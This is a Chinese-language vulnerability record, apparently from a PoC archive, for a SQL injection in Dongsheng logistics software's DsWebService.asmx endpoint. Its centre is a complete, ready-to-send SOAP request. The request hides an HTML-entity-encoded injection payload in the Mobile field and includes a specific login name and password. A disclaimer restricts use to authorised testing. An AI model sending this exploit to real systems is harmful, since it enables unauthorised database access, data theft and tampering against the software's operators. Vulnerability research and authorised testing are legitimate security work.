---
title: 东胜物流软件 /WebService/DsWebService.asmx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,HW-2025
vendor: 东胜
product: 东胜物流软件
published: '2025-07-26'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/ahwpl9m6zPW07zAJVPL83zLQtDCAERvYICkE5sANanWi857C8fPEzjKVUlNfOSEGcpexbrxhIiJfyTKCYFdb7_FlyFay1ytpderi6pvvkMq4D6dm
references:
- https://cn-sec.com/archives/4907456.html
- https://cn-sec.com/archives/4450761.html
- https://mrxn.net/jswz/dongsheng-DsWebService-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://avd.aliyun.com/detail?id=AVD-2024-1757911
- https://mrxn.net/jswz/dongsheng-Webservice-DsWebService-XXE.html
- https://cn-sec.com/archives/3423519.html
---

# 东胜物流软件 /WebService/DsWebService.asmx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ahwpl9m6zPW07zAJVPL83zLQtDCAERvYICkE5sANanWi857C8fPEzjKVUlNfOSEGcpexbrxhIiJfyTKCYFdb7_FlyFay1ytpderi6pvvkMq4D6dm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,HW-2025
- **影响产品**：东胜物流软件
- **收录日期**：2025-07-26
- **PoC 状态**：Public

## 描述

东胜物流软件是一款专为物流行业设计的管理软件，提供全面的物流管理解决方案。该软件的 /WebService/DsWebService.asmx 接口存在SQL注入漏洞，攻击者可以通过发送特制的SOAP请求注入恶意SQL语句，从而获取数据库中的敏感信息或对数据库进行未授权操作。此漏洞可能导致数据泄露、数据篡改等严重后果。

## PoC

```http
POST /Webservice/DsWebService.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Type: application/soap+xml;charset=UTF-8;action="DsWebService/GetSeaiBsDataList"

<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:dsw="DsWebService">
   <soap:Header/>
   <soap:Body>
      <dsw:GetSeaiBsDataList>
         <!--Optional:-->
         <dsw:LoginName>qdtaize</dsw:LoginName>
         <!--Optional:-->
         <dsw:LoginPass>EBBE3242-D49E-4398-BBFE-0133CA655EB5</dsw:LoginPass>
         <!--Optional:-->
         <dsw:Mobile>&#x31;&#x27;&#x29;&#x20;&#x6f;&#x72;&#x20;&#x31;&#x3d;&#x40;&#x40;&#x56;&#x45;&#x52;&#x53;&#x49;&#x4f;&#x4e;&#x2d;&#x2d;</dsw:Mobile>
         <!--Optional:-->
         <dsw:Mblno>1</dsw:Mblno>
         <dsw:start>1</dsw:start>
         <dsw:limit>1</dsw:limit>
      </dsw:GetSeaiBsDataList>
   </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2025/2025_东胜物流软件-webservice-dswebservice-asmx-sql-注入漏洞.http`](../../pocs/2025/2025_东胜物流软件-webservice-dswebservice-asmx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://cn-sec.com/archives/4907456.html
- https://cn-sec.com/archives/4450761.html
- https://mrxn.net/jswz/dongsheng-DsWebService-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://avd.aliyun.com/detail?id=AVD-2024-1757911
- https://mrxn.net/jswz/dongsheng-Webservice-DsWebService-XXE.html
- https://cn-sec.com/archives/3423519.html
